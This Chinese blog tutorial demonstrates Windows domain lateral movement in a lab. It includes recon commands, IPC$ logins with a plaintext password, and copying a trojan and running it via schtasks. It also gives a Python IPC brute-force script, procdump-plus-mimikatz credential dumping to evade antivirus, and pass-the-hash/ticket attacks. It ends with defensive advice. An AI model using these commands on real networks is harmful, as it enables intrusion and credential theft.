原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247488646&idx=1&sn=8df8f8ba9f9ec217511ef1b7ebfdb818&chksm=c018de8ef76f5798a3445fc187dd14e9a0806972239e41ce2456f9fb94469fa0908e977cebe0

# 04 内网渗透实战：从一台 webserver 到域控，横移的四板斧

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-11-03 08:15

![封面图](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_01.jpg)


外围打点拿下一台 webserver，只是敲门。真正的战场在门后面——那台机器大概率不在域里待着白待，一张内网拓扑、一堆重复的域口令，才是横向移动的原材料。

这篇文章用一套内网靶场环境做演示，把横移的完整链路走一遍：先在落点机器上把信息摸清，再用 IPC 建立通道，然后靠计划任务、SMB、WMI 三类方式把命令送到别的机器上跑，最后聊到拿不到明文密码时的 hash 传递和票据攻击。

先说清楚定位：文中操作都拆得很细，是为了讲明白原理；实战里大家用的是 CS、各类集成化框架，很少手敲这些命令。但拆开来看每一步，免杀的时候往往就得把某一环单独拎出来处理——这也是拆开讲的价值。

## 一、踩点：在落点机器上摸清家底

拿到一台机器，先回答三个问题：这是什么系统、它在域里什么角色、周围还有谁。

系统版本和补丁情况决定能打哪些内核漏洞：

```
systeminfo
```

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_02.png)

服务列表里通常能看出主机角色（有没有 DNS、KDC 这类域服务）：

```
net start
```

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_03.png)

进程和端口是判断"这台机器平时干什么的"最直接的材料：

```
tasklist
netstat -ano
```

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_04.png)

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_05.png)

接下来确认域的存在和结构。`net view /domain` 列出域，`ipconfig /all` 里能拿到主 DNS 后缀（域 DNS 名）：

```
net view /domain
ipconfig /all
net view
```

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_06.png)

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_07.png)

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_08.png)

`net time /domain` 是个巧妙的定位域控手法：域内机器时间都跟 DC 同步，这个命令返回的时间服务器往往就是 DC：

```
net time /domain
```

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_09.png)

登录信息和当前用户身份用下面两条拿全，`whoami /all` 里的 SID 之后做票据攻击会用到：

```
nslookup 域名
net config workstation
whoami /all
```

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_10.png)

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_11.png)

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_12.png)

域用户清单是后面爆破的字典来源：

```
net user /domain
```

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_13.png)

这个命令在 DC 上直接可用；在其他域主机上跑，需要目标开放 DC 的 RPC 服务：

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_14.png)

存活探测用系统自带命令最省事——不用落地任何文件，也就不存在免杀问题：

```
for /L %I in (1,1,254) DO @ping -w 1 -n 1 192.168.52.%I | findstr "TTL="
```

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_15.png)

nmap、masscan 这类第三方工具当然更快，但落地就可能被杀，取舍看现场。这套靶场里还有台 STU1 之前没探到，原因就是它开了防火墙禁 ping——关掉防火墙后主机就现形了：

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_16.png)

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_17.png)

凭据获取按平台选工具：Windows 用 mimikatz，Linux 用 mimipenguin；浏览器、数据库等各协议口令可以用 LaZagne（全平台、覆盖广但深度一般）或 XenArmor（Win、付费）。

mimikatz 是第三方程序，直接传上去大概率被杀。通用的绕法是借微软自家的 procdump：把 procdump 传上去 dump lsass（产出的文件不可读），拖回本地再用 mimikatz 解析——杀软对官方签名工具一般不拦。

mimikatz：https://github.com/gentilkiwi/mimikatz/releases procdump：https://docs.microsoft.com/zh-cn/sysinternals/downloads/procdump

## 二、通道：SMB、IPC、WMI 三个词到底什么关系

内网横移的本质是"拿已知口令开更多的门"。域环境里几百号人共用一套密码策略，口令重合度极高——拿到一个域用户的密码，就能反复试别的机器，字典越滚越大，直到摸到 DC。

开门用的协议就三个，很多文章把它们混着讲，这里一次理清。

**SMB 是干活的协议**：客户端/服务器模式的请求响应协议，读写文件、访问共享目录、打印机、命名管道都走它。端口上有个历史演变：Windows NT 时代 SMB 架在 NBT（NetBIOS over TCP/IP）上，用 137/138（UDP）加 139（TCP）；Windows 2000 起可以直接走 445。可以理解为 445 是 139 的升级版，条件允许时优先 445，两者不冲突。

**IPC 是连接的通道**：命名管道（Named Pipes）是 Windows 支持的一种进程间通信机制，跨机器也能用，并且吃到了 Windows 内建 ACL 的安全特性。建立 IPC 连接的本质，就是通过提供可信的用户名口令，在两台机器之间打通一条可加密交换数据的管道——这正是爆破的载体。注意 IPC 依赖 139 或 445 端口。局域网里命名管道比 TCP/IP 套接字更快也更安全（可以只开管道、关 TCP/IP 共享来收攻击面），这是管理员爱用它、我们也能用它的重要原因。

**WMI 是管理的接口**：它给脚本语言（VBScript、PowerShell）提供本地和远程管理 Windows 的统一接口，我们在 cmd/powershell 里敲的很多命令都由它支撑。远程管理绕不开一组端口：22（ssh）、23（telnet）、139/445（前面说过）、3389（rdp），其中最值得单独讲的是 135——它承载 RPC 服务并支持 DCOM，让一台机器上的程序能调用另一台机器上的代码。RPC 是本地过程调用（LPC）的网络版，远程 IPC 的建立就靠它。

一句话收拢：**SMB 负责共享、IPC 负责连接、WMI 负责管理**，共享里包含命名管道，连接建立在 SMB 之上，管到底则依托 WMI。后面所有横移手法，都是在这三件套上换姿势。

## 三、第一板斧：计划任务（at / schtasks）

适用前提：已拿下 webserver、手里有某域用户的明文账密、知道其他机器的用户名和 IP。

流程四步：建 IPC 连接 → 拷脚本过去 → 定时执行 → 断开连接：

![](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_18.png)

```
net use
```

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_19.png)

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_20.png)

先跟目标 192.168.52.143 建立 IPC 连接（需要明文密码）：

```
net use \192.168.52.143\ipc$ "hongrisec@2021" /user:god\administrator
```

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_21.png)

木马文件先放到 webserver 上，再通过 IPC 从 webserver 拷到目标：

```
copy C:\Users\liukaifeng01\Desktop\muma.exe \192.168.52.143\C$
```

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_22.png)

定时任务的命令按系统版本分两条线：Win2012 以下用 `at`，以上用 `schtasks`。

老系统：

```
at \192.168.52.143 15:30 C:\muma.exe
```

新系统，创建、运行、清除各一条：

```
schtasks /create /s 192.168.52.143 /ru "SYSTEM" /tn adduser /sc DAILY /tr C:\muma.exe /F
schtasks /run /s 192.168.52.143 /tn adduser
schtasks /delete /s 192.168.52.143 /tn adduser
```

不想敲这些也可以用 impacket 里的 atexec.exe，远程连接执行命令一条龙：

python 版：https://github.com/SecureAuthCorp/impacket exe 版：https://gitee.com/RichChigga/impacket-examples-windows

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_23.png)

规模化的时候，把"用户字典 × IP 字典 × 密码字典"做笛卡尔积批量碰撞，连上哪台就打哪台，打下来再收新密码进字典，循环直到 DC。bat 只能遍历一个变量，三重循环用 python 写顺手，但目标机器多半没 python 环境，用 pyinstaller 打成 exe 再带过去：

```
pip install pyinstaller
pyinstaller -F app.py
import os,time
ips={
'192.168.3.21',
'192.168.3.25',
'192.168.3.29',
'192.168.3.30',
'192.168.3.31',
'192.168.3.33'
}

users={
'Administrator',
'boss',
'dbadmin',
'fileadmin',
'mack',
'mary',
'vpnadm',
'webadmin'
}
passs={
'admin',
'admin!@#45',
'Admin12345'
}

for ip in ips:
    for user in users:
        for mima in passs:
            exec="net use "+ ""+ip+'\ipc$ '+mima+' /user:god'+user
            print('--->'+exec+'<---')
            os.system(exec)
            time.sleep(1)
```

## 四、第二板斧：SMB 与 WMI 执行

思路不变，换执行载体。psexec 出自微软官方 pstools，自带官方签名，免杀压力小；smbexec 走类似路径。

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_24.png)

顺带纠正一个常见说法：有材料讲 psexec 第二种用法和 smbexec"无需建立 IPC 连接"，实际并不成立——这几种方法本质都建立在 IPC 共享之上，给明文账密时同样要建连接，只是命令形态不同。

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_25.png)

另一个要点：官方工具不支持 hash 连接。想用 hash 直接横移，得换 impacket（能传 hash 并直接执行命令，自带提权、命令简洁），代价是三方工具、需要免杀。

把端口关系再钉一遍：这一板斧全部依赖 139/445 的 SMB 共享，同时离不开 135——远程 IPC 的建立靠它。管理员用这套做远程运维，我们则利用验证过程的回显来爆破。

## 五、第三板斧：PTH / PTK / PTT

先交代为什么会有这一板斧：Win2012 起 wdigest 默认关闭，内存里抓不到明文；2012 以下的机器打了 KB2871997 补丁同样抓不到。拿不到明文，前面靠口令的手法全失效，出路有三条：hash 传递横移、改注册表把 Wdigest Auth 打开再抓、或者拿 hash 去 hashcat 离线破。

三类攻击先分清：PTH（pass the hash，LM/NTLM）、PTK（pass the key，AES256）、PTT（pass the ticket）。前两个 mimikatz 都能做；注意 PTK 要求打过 KB2871997 补丁。

认证算法上，个人系统 Vista 之后、服务器 2003 之后都改用 NTLM Hash。只有 hash 的情况下，本机破解或用 impacket 都行，后者能传 hash 直接执行命令，强但易被杀。

hashcat：https://github.com/hashcat/hashcat

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_26.png)

PTT 是另一套玩法，攻击面从 NTLM 换成了 Kerberos。域内认证流程简单过一遍：

① 客户机把明文密码做 NTLM 哈希，连同时间戳用 krbtgt 密码 hash 加密后发给 KDC（域控），KDC 验证通过后签发 TGT；

② TGT 加密签名后回给客户机，域内只有 krbtgt 能读它；

③ 客户机拿 TGT 向 KDC 换目标服务的 TGS；

④ 校验通过后，目标服务账户的 NTLM 连同 TGT 加密返回。

说白了，票据就是一张cookie：拿到没过期的（主机登录后十小时左右失效），注入内存伪装身份就能过认证。

![image](04_内网渗透实战：从一台_webserver_到域控，横移的四板斧_img_27.png)

利用入口两条路：MS14-068 漏洞或 kekeo 工具：

MS14-068：https://github.com/abatchy17/WindowsExploits/tree/master/MS14-068 kekeo：https://github.com/gentilkiwi/kekeo/releases

## 写在最后

整条横移链拉直了看：信息收集定目标 → IPC 建通道 → 计划任务/SMB/WMI 执行 → 凭据抓取再扩张，循环到 DC。防守侧也是对着这条链设卡的：把 KB2871997 打齐、关 wdigest、收紧 135/139/445 的访问策略、对批量 IPC 建连行为告警——横移的每一环都有对应的检测点。

参考：

```
SQL Server 中的命名管道（named pipe）及其使用
进程间通信（IPC）：共享内存和消息队列原理详解
命名管道 / TCP/IP 协议 / 匿名管道
Windows 系统安全 | IPC$ 共享和其他共享（C$、D$、Admin$）
```
